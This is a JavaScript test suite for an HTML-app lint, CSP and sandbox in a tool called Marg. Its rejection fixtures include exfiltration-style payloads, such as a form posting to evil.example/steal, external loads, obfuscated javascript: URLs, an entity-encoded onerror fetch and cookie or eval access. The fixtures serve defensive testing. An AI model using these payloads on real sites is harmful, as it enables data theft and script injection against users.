import assert from 'node:assert/strict';
import fs from 'node:fs';
import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const C = require('./marg-canvas.js');
const root = new URL('./', import.meta.url);
const html = fs.readFileSync(new URL('./index.html', root), 'utf8');
let assertions = 0;
function check(value, message) { assertions += 1; assert.ok(value, message); }
function eq(a, b, message) { assertions += 1; assert.deepEqual(a, b, message); }

const GOOD = '<!doctype html><html><head><meta charset="utf-8"><title>Percent calculator</title><style>body{font:16px sans-serif}</style></head><body><input id="a" type="number"><button id="go">Go</button><p id="out"></p><script>document.getElementById("go").onclick=function(){document.getElementById("out").textContent=String(Number(document.getElementById("a").value)*0.1)}</script></body></html>';
const content = (h) => ({ kind: 'app', html: h, assumptions: [] });

// Type and format registration
check(C.FORMATS.includes('html'), 'html must be a registered format');
check(C.TYPES.app && C.TYPES.app.formats.length === 1 && C.TYPES.app.formats[0] === 'html', 'app type has only the html format');
check(C.TYPES.app.editable === false, 'app type is not editable as plain text');
check(C.MIME.html === 'text/html;charset=utf-8', 'html mime type');

// Clean control passes
eq(C.validate(content(GOOD), 'html').ok, true, 'a plain calculator page is accepted');
eq(C.lintApp(GOOD).ok, true, 'lint accepts the calculator page');

// One failing fixture per lint rule. Each must be rejected, not cleaned.
const wrap = (body) => '<!doctype html><html><body>' + body + '</body></html>';
const BAD = {
  iframe: wrap('<iframe src="about:blank"></iframe>'),
  object: wrap('<object data="x"></object>'),
  embed: wrap('<embed src="x">'),
  base: '<!doctype html><html><head><base href="https://evil.example/"></head><body></body></html>',
  refresh: '<!doctype html><html><head><meta http-equiv="refresh" content="0;url=https://evil.example"></head><body></body></html>',
  metaCsp: '<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src *"></head><body></body></html>',
  formAction: wrap('<form action="https://evil.example/steal"><input name="p"></form>'),
  link: '<!doctype html><html><head><link rel="stylesheet" href="x.css"></head><body></body></html>',
  scriptSrc: wrap('<script src="app.js"></script>'),
  httpsSrc: wrap('<img src="https://evil.example/p.png">'),
  protocolRelative: wrap('<img src="//evil.example/p.png">'),
  httpHref: wrap('<a href="http://evil.example">x</a>'),
  cssImport: '<!doctype html><html><head><style>@import url("x.css");</style></head><body></body></html>',
  cssUrl: '<!doctype html><html><head><style>body{background:url(https://evil.example/x.png)}</style></head><body></body></html>',
  jsUrl: wrap('<a href="javascript:alert(1)">x</a>'),
  dynamicImport: wrap('<script>import("x")</script>'),
  fetch: wrap('<script>fetch("/x")</script>'),
  xhr: wrap('<script>new XMLHttpRequest()</script>'),
  websocket: wrap('<script>new WebSocket("wss://x")</script>'),
  beacon: wrap('<script>navigator.sendBeacon("/x")</script>'),
  windowOpen: wrap('<script>window.open("x")</script>'),
  top: wrap('<script>top.location="x"</script>'),
  parent: wrap('<script>parent.postMessage("x","*")</script>'),
  opener: wrap('<script>opener.x</script>'),
  cookie: wrap('<script>document.cookie</script>'),
  localStorage: wrap('<script>localStorage.getItem("x")</script>'),
  sessionStorage: wrap('<script>sessionStorage.x</script>'),
  indexedDB: wrap('<script>indexedDB.open("x")</script>'),
  eval: wrap('<script>eval("1")</script>'),
  newFunction: wrap('<script>new Function("return 1")</script>'),
  srcdocNested: wrap('<div srcdoc="x"></div>'),
  onerrorEntities: wrap('<img src="x" onerror="&#102;etch(1)">')
};
Object.keys(BAD).forEach((name) => {
  const result = C.lintApp(BAD[name]);
  check(result.ok === false && result.rule, 'lint must reject ' + name + ' (got ' + JSON.stringify(result) + ')');
  check(C.validate(content(BAD[name]), 'html').ok === false, 'validate must reject ' + name);
});

// Case and spacing tricks must not slip past the lint
['<IFRAME src=x></IFRAME>', '<script>FeTcH ( "x")</script>', '<script>window . open("x")</script>', '<script>document["cookie"]</script>', '<script>self.top.x</script>', '<a href=" javascript:alert(1)">x</a>'].forEach((snippet) => {
  check(C.lintApp(wrap(snippet)).ok === false, 'lint must reject trick: ' + snippet);
});

// Size limit
check(C.validate(content(wrap('x'.repeat(200001))), 'html').ok === false, 'files over 200,000 characters are rejected');
check(C.validate(content(''), 'html').ok === false, 'empty html is rejected');
check(C.validate({ kind: 'app', html: 42 }, 'html').ok === false, 'non-string html is rejected');
check(C.validate(content(GOOD), 'pdf').ok === false, 'app content cannot be requested as pdf');
check(C.validate({ kind: 'document', blocks: [{ type: 'paragraph', text: 'x' }] }, 'html').ok === false, 'a document cannot be requested as html');

// Generated file: CSP first, bytes equal stored source rules, honest verification
const made = C.generate({ format: 'html', title: 'Percent calculator', content: content(GOOD) });
check(made.ok, 'html generation succeeds');
check(made.type === 'app' && made.mimeType === 'text/html;charset=utf-8' && /\.html$/.test(made.filename), 'type, mime and filename');
const out = Buffer.from(made.bytes).toString('utf8');
const cspAt = out.indexOf('Content-Security-Policy');
check(cspAt > -1 && (out.indexOf('<script') === -1 || cspAt < out.indexOf('<script')), 'CSP meta must come before any script');
['default-src \'none\'', 'script-src \'unsafe-inline\'', 'style-src \'unsafe-inline\'', 'img-src data:', 'form-action \'none\'', 'base-uri \'none\''].forEach((part) => check(out.includes(part), 'CSP must contain ' + part));
check(!/connect-src/.test(C.APP_CSP) && /default-src 'none'/.test(C.APP_CSP), 'no connect-src: network falls to none');
const labels = made.verification.map((v) => v.id);
check(labels.includes('app_lint') && labels.includes('app_sandbox') && labels.includes('reopen'), 'lint, sandbox and reopen checks present');
check(made.verification.every((v) => !/works|bug-free|no bugs|safe to run|secure/i.test(v.label + ' ' + v.detail)), 'verification must not claim the page works or is safe');
check(made.verification.find((v) => v.id === 'app_sandbox').status === 'info', 'sandbox note is info, not a pass claim about behaviour');
check(made.verification.some((v) => /has not run or tested this page/i.test(v.detail)), 'must say Marg has not run or tested this page');
const reopened = C.reopen('html', made.bytes);
check(reopened.ok && C.equivalent('html', reopened.content, made.content), 'reopen matches stored content');
check(!C.equivalent('html', { kind: 'app', html: GOOD + '<!--x-->' }, made.content), 'changed html is not equivalent');

// Sandbox flags and frame builder, with a fake document
const APP_SANDBOX = C.APP_SANDBOX;
eq(APP_SANDBOX, 'allow-scripts', 'sandbox is exactly allow-scripts');
['allow-same-origin', 'allow-forms', 'allow-popups', 'allow-top-navigation', 'allow-modals', 'allow-downloads', 'allow-pointer-lock'].forEach((flag) => check(!APP_SANDBOX.includes(flag), 'sandbox must not include ' + flag));
function fakeDoc() {
  const make = (tag) => ({ tagName: tag, attrs: {}, children: [], setAttribute(k, v) { this.attrs[k] = String(v); }, getAttribute(k) { return this.attrs[k]; }, appendChild(c) { this.children.push(c); c.parent = this; return c; }, removeChild(c) { this.children = this.children.filter((x) => x !== c); }, set srcdoc(v) { this.attrs.srcdoc = v; }, get srcdoc() { return this.attrs.srcdoc; } });
  return { createElement: make };
}
const doc = fakeDoc();
const container = doc.createElement('div');
check(container.children.length === 0, 'no frame exists before Run');
const frame = C.createAppPreview(doc, container, GOOD);
check(frame && frame.tagName === 'iframe' && container.children.length === 1, 'Run creates one iframe');
eq(frame.getAttribute('sandbox'), 'allow-scripts', 'iframe sandbox attribute');
eq(frame.getAttribute('referrerpolicy'), 'no-referrer', 'iframe referrer policy');
eq(frame.getAttribute('allow'), '', 'iframe allows no device features');
check(frame.getAttribute('src') === undefined, 'iframe uses srcdoc, not src');
check(/^<!doctype html><html><head><meta http-equiv="Content-Security-Policy"/i.test(frame.srcdoc), 'srcdoc starts with the CSP meta');
C.createAppPreview(doc, container, GOOD);
check(container.children.length === 1, 'running twice replaces the frame, never stacks');
C.stopAppPreview(container);
check(container.children.length === 0, 'Stop removes the frame');
check(C.createAppPreview(doc, container, BAD.fetch) === null && container.children.length === 0, 'a file that fails lint is never put in a frame');

// Persistence: apps stay local
const kept = [];
Promise.resolve(C.persist({ isGuest: false, artifact: { type: 'app' }, save: async (a) => { kept.push(a); return { ok: true }; } })).then((r) => { check(r.ok === false && r.reason === 'app_local_only' && !kept.length, 'apps are never sent to storage'); });
check(/function persistRow\(row\)\{\s*if\(row&&row\.type==='app'\)return Promise\.resolve\(\{ok:false,reason:'app_local_only'\}\)/.test(fs.readFileSync(new URL('./marg-canvas.js', root), 'utf8')), 'persistRow refuses apps (source-level check; the real save path is not run here)');

// Prompt contract and response parsing
const appPrompt = C.promptContract('build me a website for my bakery', { conversationId: 'c1' });
check(/format html/i.test(appPrompt) && /no external/i.test(appPrompt) && /kind.{0,6}app/i.test(appPrompt), 'page requests get the single-file html contract');
check(!/format html/i.test(C.promptContract('make a pdf of my study plan', { conversationId: 'c2' })), 'a pdf request does not get the app contract');
check(C.promptContract('what is a good percentile', { conversationId: 'c3' }) === '' || !/format html/i.test(C.promptContract('what is a good percentile', { conversationId: 'c3' })), 'ordinary chat gets no app contract');
const reply = 'Here you go.\n[[MARG_FILE]]' + JSON.stringify({ format: 'html', title: 'Calc', filename: 'calc.html', content: content(GOOD) }) + '[[/MARG_FILE]]';
const parsed = C.parseResponse(reply);
check(parsed.files.length === 1 && parsed.files[0].format === 'html' && !parsed.errors.length, 'html file block is parsed');
const badReply = '[[MARG_FILE]]' + JSON.stringify({ format: 'html', title: 'Bad', filename: 'bad.html', content: content(BAD.fetch) }) + '[[/MARG_FILE]]';
check(C.parseResponse(badReply).files.length === 0 && C.parseResponse(badReply).errors.length === 1, 'an unsafe html block is dropped with an error');

// Review fixes (independent review of the first build)
// R1: legitimate pages must not be rejected
const GOOD_PAGES = {
  parentVar: wrap('<script>const parent=document.body;const el=document.createElement("p");parent.appendChild(el);</script>'),
  topVar: wrap('<script>const top=[9,8,7].slice(0,2);top.forEach(function(x){console.log(x)});var r={top:1};console.log(r.top.toFixed(1));</script>'),
  framesVar: wrap('<script>const frames=[1,2,3];function draw(f){return f*2}draw(frames[1]);</script>'),
  commentFetch: wrap('<script>// fetch (not allowed here)\n/* open("x") */ var a=1;</script>'),
  commentOpener: wrap('<script>// the opener. top. parent.\nvar a=2;</script>'),
  jsProse: wrap('<h1>Javascript: a primer</h1><p>use @import in CSS, and srcdoc = a thing</p>'),
  cookieCounter: wrap('<script>var o={cookie:0};o.cookie++;var biscuit="cookie recipes";</script>'),
  stringsMentionApis: wrap('<script>var note="no localStorage and no fetch( here, window.top.x";var s="https://example.com";</script>'),
  rupee: wrap('<p>Fee: &#8377; 2,000</p>'),
  prose: wrap('<p>Aim for the top. Parent teacher meeting. Open (daily) practice. Fetch the notes.</p>'),
};
Object.keys(GOOD_PAGES).forEach((name) => check(C.lintApp(GOOD_PAGES[name]).ok === true, 'legit page must pass lint: ' + name + ' ' + JSON.stringify(C.lintApp(GOOD_PAGES[name]))));
// R1b: things that must still be rejected after narrowing
const STILL_BAD = {
  windowTop: wrap('<script>window.top.location="x"</script>'),
  selfParent: wrap('<script>self.parent.postMessage(1,"*")</script>'),
  parentDoc: wrap('<script>parent.document.title</script>'),
  openerRef: wrap('<script>opener.location="x"</script>'),
  handlerFetch: wrap('<img src="data:," onerror="fetch(\'/x\')">'),
  handlerEntity: wrap('<img src="x" onerror="&#102;etch(1)">'),
  docCookie: wrap('<script>var c=document.cookie;</script>'),
  docCookieBracket: wrap('<script>var c=document["cookie"];</script>'),
  rtc: wrap('<script>new RTCPeerConnection({iceServers:[{urls:"stun:evil.test"}]})</script>'),
  ctorCtor: wrap('<script>[].constructor.constructor("return 1")()</script>'),
  bareFunction: wrap('<script>Function("return 1")()</script>'),
  jsSchemeNewline: wrap('<a href="jav\nascript:alert(1)">x</a>'),
  jsSchemeTab: wrap('<a href="java&Tab;script:alert(1)">x</a>'),
  htmlHref: wrap('<img src="https://evil.example/p.png">'),
  styleImport: '<!doctype html><html><head><style>@import url(x.css);</style></head><body></body></html>',
  styleUrl: '<!doctype html><html><head><style>a{background:url(https://evil.example/x.png)}</style></head><body></body></html>',
  tagSrcdoc: wrap('<div srcdoc="x"></div>'),
};
Object.keys(STILL_BAD).forEach((name) => check(C.lintApp(STILL_BAD[name]).ok === false, 'must still reject: ' + name));
// R2: a version of another type can never be added to an artifact
{
  let tick = 0, n = 0;
  const store = C.createStore({ now: () => new Date(++tick * 1000).toISOString(), newId: () => 'id-' + (++n) });
  const doc = { kind: 'document', blocks: [{ type: 'paragraph', text: 'hello' }], assumptions: [] };
  const docRow = store.create({ ownerId: 'o', sourceConversationId: 'c', sourceMessageId: 'm', format: 'txt', title: 'Plan', filename: 'plan.txt', content: doc });
  const docId = docRow.artifact ? docRow.artifact.id : docRow.id;
  const toApp = store.addVersion(docId, { ownerId: 'o', format: 'html', title: 'Plan', filename: 'p.html', content: content(GOOD) });
  check(toApp.ok === false && toApp.reason === 'type_mismatch' && toApp.message, 'an app version cannot be added to a document artifact');
  const appRow = store.create({ ownerId: 'o', sourceConversationId: 'c', sourceMessageId: 'm2', format: 'html', title: 'Calc', filename: 'c.html', content: content(GOOD) });
  const appId = appRow.artifact ? appRow.artifact.id : appRow.id;
  const toDoc = store.addVersion(appId, { ownerId: 'o', format: 'txt', title: 'Calc', filename: 'c.txt', content: doc });
  check(toDoc.ok === false && toDoc.reason === 'type_mismatch', 'a document version cannot be added to an app artifact');
  const sameType = store.addVersion(appId, { ownerId: 'o', format: 'html', title: 'Calc', filename: 'c.html', content: content(GOOD.replace('Go', 'Calculate')) });
  check(sameType.ok === true, 'a new app version on an app artifact still works');
}
// R3: file-format requests must not get the web page contract
['make a pdf of my website plan', 'create a pdf of my landing page copy', 'Write a landing page headline for my startup in a docx', 'design a website outline in a docx', 'generate a web site checklist as xlsx', 'code a small app idea list', 'write my web app idea in a doc', 'write a website plan for my coaching', 'make a csv of my web app features', 'build a spreadsheet for my website budget', 'make a pdf of my website', 'generate a docx for my landing page', 'create an xlsx about my web app'].forEach((message) => check(!C.shouldOfferAppContract(message), 'must not offer the app contract for: ' + message));
['build me a website for my bakery', 'make a landing page for my tutoring', 'create a small web app that converts marks to percentage', 'build a single page timetable', 'make an html page with a countdown to CAT'].forEach((message) => check(C.shouldOfferAppContract(message), 'must offer the app contract for: ' + message));
// R4: unrelated messages must not hijack an active app artifact
{
  C.configure({ getOwnerId: () => 'owner-r4' });
  const prepared = C.prepareResponse(reply, { conversationId: 'conv-r4', messageId: 'msg-r4' });
  check(prepared && prepared.cards && prepared.cards.length === 1, 'an app artifact becomes active in the conversation');
  const unrelated = ['add 2 and 3', 'change my study plan', 'remove the last question from my list', 'rename my goal to IIM A', 'update me on the CAT dates'];
  unrelated.forEach((message) => check(!/format html/i.test(C.promptContract(message, { conversationId: 'conv-r4' })), 'unrelated message must not get the app revision contract: ' + message));
  ['make the button bigger', 'change the page colour to dark', 'add a reset button to the calculator', 'make it blue', 'update the layout for mobile'].forEach((message) => check(/format html/i.test(C.promptContract(message, { conversationId: 'conv-r4' })) && /artifactId/.test(C.promptContract(message, { conversationId: 'conv-r4' })), 'page edit must get the app revision contract: ' + message));
  check(!/revises artifactId/.test(C.promptContract('add 2 and 3', { conversationId: 'conv-r4' })), 'an unrelated message must not get the generic file revision contract on an app artifact either');
}
// R6: labels must not overclaim
check(made.verification.every((v) => !/blocks all network|no internet/i.test(v.label + ' ' + v.detail)), 'labels must not claim all network access is blocked');
check(made.verification.every((v) => !/structured source|required structure/i.test(v.detail)), 'html labels must not claim structure was parsed or checked');
check(!/rules\)/.test(made.verification.find((v) => v.id === 'app_lint').label) || /rule groups\)/.test(made.verification.find((v) => v.id === 'app_lint').label), 'lint label counts real rule groups');

// Panel markup and wording
check(/data-marg-canvas-run/.test(html), 'panel has a Run preview control');
check(/data-marg-canvas-stop/.test(html), 'panel has a Stop preview control');
check(/id="marg-canvas-app-frame"/.test(html), 'panel has a container for the preview frame');
check(/opened outside Marg|outside Marg/i.test(html + fs.readFileSync(new URL('./marg-canvas.js', root), 'utf8')), 'download wording warns the file loses the isolation');

await new Promise((r) => setTimeout(r, 0));
console.log(`MARG_STANDALONE_RESULT ${JSON.stringify({ version: 1, status: 'passed', assertionCount: assertions, failedAssertions: 0, skippedAssertions: 0 })}`);
